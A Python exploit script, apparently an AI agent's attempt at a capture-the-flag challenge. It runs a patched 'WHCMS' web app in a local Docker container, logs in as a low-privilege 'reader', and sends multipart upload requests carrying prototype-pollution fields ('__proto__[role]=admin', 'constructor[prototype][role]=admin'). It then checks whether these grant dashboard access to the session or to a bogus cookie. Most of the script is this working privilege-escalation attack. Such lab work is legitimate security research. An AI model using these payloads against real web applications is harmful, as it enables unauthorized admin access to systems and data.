#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
import hashlib
import http.client
import json
import os
import re
import shutil
import sqlite3
import subprocess
import time
import urllib.parse


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "pp_multipart_field_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex08-pp-multipart"
PORT = 18110
HOOK_LOG = OUT / "pp_hook.log"


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def chmod_tree(path: Path):
    for p in path.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def request(method, path, body=None, headers=None, timeout=5):
    headers = dict(headers or {})
    if isinstance(body, str):
        body = body.encode()
    if body is not None:
        headers.setdefault("Content-Length", str(len(body)))
    conn = http.client.HTTPConnection("127.0.0.1", PORT, timeout=timeout)
    conn.request(method, path, body=body, headers=headers)
    res = conn.getresponse()
    data = res.read()
    conn.close()
    return {"status": res.status, "headers": dict(res.getheaders()), "body": data.decode("utf-8", "replace"), "body_len": len(data)}


def seed_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    seed = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in ["data/whcms.sqlite", "data/admin-note.txt", "config/uov_meta.json", "config/uov_public.bin", "logs/uov-selftest.log", "run/uov_private.json", "run/signer_secret"]:
        shutil.copy2(seed / rel, RUNTIME / rel)
    conn = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    conn.execute("update users set password_hash=? where username='reader'", (hashlib.sha256(b"readerpw").hexdigest(),))
    conn.commit()
    conn.close()
    chmod_tree(OUT)


def start_stack():
    run(["docker", "rm", "-f", NAME])
    subprocess.run(["python3", str(ATTEMPT / "patch_web_pp.py")], cwd=CHAL, check=True)
    sh = """
set -euo pipefail
gosu whcms /app/bin/whcms-signer > /work/solve/attempt-codex-08/pp_multipart_field_probe/signer.stdout 2> /work/solve/attempt-codex-08/pp_multipart_field_probe/signer.stderr &
gosu whcms /app/bin/whws > /work/solve/attempt-codex-08/pp_multipart_field_probe/whws.stdout 2> /work/solve/attempt-codex-08/pp_multipart_field_probe/whws.stderr &
gosu whcms /work/solve/attempt-codex-08/whcms-web-pp-hooked > /work/solve/attempt-codex-08/pp_multipart_field_probe/web.stdout 2> /work/solve/attempt-codex-08/pp_multipart_field_probe/web.stderr &
sleep 300
""".strip()
    cmd = ["docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64", "-p", f"127.0.0.1:{PORT}:3000", "-v", f"{CHAL}:/work", "-v", f"{RUNTIME/'data'}:/app/data", "-v", f"{RUNTIME/'config'}:/app/config", "-v", f"{RUNTIME/'logs'}:/app/logs", "-v", f"{RUNTIME/'uploads'}:/app/uploads", "-v", f"{RUNTIME/'run'}:/run/whcms", "-e", f"WHCMS_PP_HOOK_LOG=/work/solve/attempt-codex-08/pp_multipart_field_probe/pp_hook.log", "--entrypoint", "/bin/bash", IMAGE, "-lc", sh]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    for _ in range(80):
        try:
            if request("GET", "/", timeout=1)["status"] == 200:
                return proc
        except Exception:
            pass
        if proc.poll() is not None:
            break
        time.sleep(0.25)
    raise RuntimeError("stack not ready")


def cookie_pair(resp):
    raw = resp["headers"].get("Set-Cookie", "")
    return raw.split(";", 1)[0] if raw else ""


def multipart(file_field: str, fields: list[tuple[str, str]]):
    boundary = "----codex08fieldboundary"
    parts = []
    for name, value in fields:
        parts.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n".encode())
    parts.append(
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"{file_field}\"; filename=\"tiny.png\"\r\n"
        "Content-Type: image/png\r\n\r\n\x89PNG\r\n\x1a\nnotreally\r\n".encode("latin1")
    )
    parts.append(f"--{boundary}--\r\n".encode())
    return boundary, b"".join(parts)


def main():
    seed_runtime()
    proc = None
    result = {}
    try:
        proc = start_stack()
        login = request("GET", "/login?" + urllib.parse.urlencode({"username": "reader", "password": "readerpw"}))
        sid = cookie_pair(login)
        dash = request("GET", "/dashboard", headers={"Cookie": sid})
        log0 = HOOK_LOG.read_text(errors="replace") if HOOK_LOG.exists() else ""
        method_lines = [line for line in log0.splitlines() if "MULTER_METHOD" in line]
        fields = sorted(set(re.findall(r'MULTER_METHOD\s+\w+\s+\[?"?([A-Za-z0-9_-]+)"?', "\n".join(method_lines))))
        if not fields:
            fields = ["image", "file", "media", "upload"]
        probes = []
        pp_fields = [("__proto__[role]", "admin"), ("__proto__[username]", "whale"), ("constructor[prototype][role]", "admin"), ("constructor[prototype][username]", "whale")]
        for field in fields:
            boundary, body = multipart(field, pp_fields)
            resp = request("POST", "/upload", body=body, headers={"Cookie": sid, "Content-Type": f"multipart/form-data; boundary={boundary}"})
            after = request("GET", "/dashboard")
            bad = request("GET", "/dashboard", headers={"Cookie": "sid=bad"})
            probes.append({"field": field, "response": {"status": resp["status"], "len": resp["body_len"], "prefix": resp["body"][:180]}, "after": after["status"], "bad": bad["status"]})
        time.sleep(1)
        result = {"sid": sid, "dashboard_status": dash["status"], "multer_lines": method_lines, "fields": fields, "probes": probes, "hook_log": HOOK_LOG.read_text(errors="replace") if HOOK_LOG.exists() else "", "web_stderr": (OUT / "web.stderr").read_text(errors="replace") if (OUT / "web.stderr").exists() else ""}
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()
    result["interesting"] = [p for p in result.get("probes", []) if p["response"]["status"] not in (302, 303, 400, 401, 403, 404, 500) or p["after"] != 302 or p["bad"] != 302]
    (OUT / "report.json").write_text(json.dumps(result, indent=2))
    print(json.dumps({"fields": result.get("fields"), "multer_lines": result.get("multer_lines"), "probes": result.get("probes"), "interesting": result.get("interesting"), "stderr_tail": result.get("web_stderr", "")[-1000:]}, indent=2))


if __name__ == "__main__":
    main()
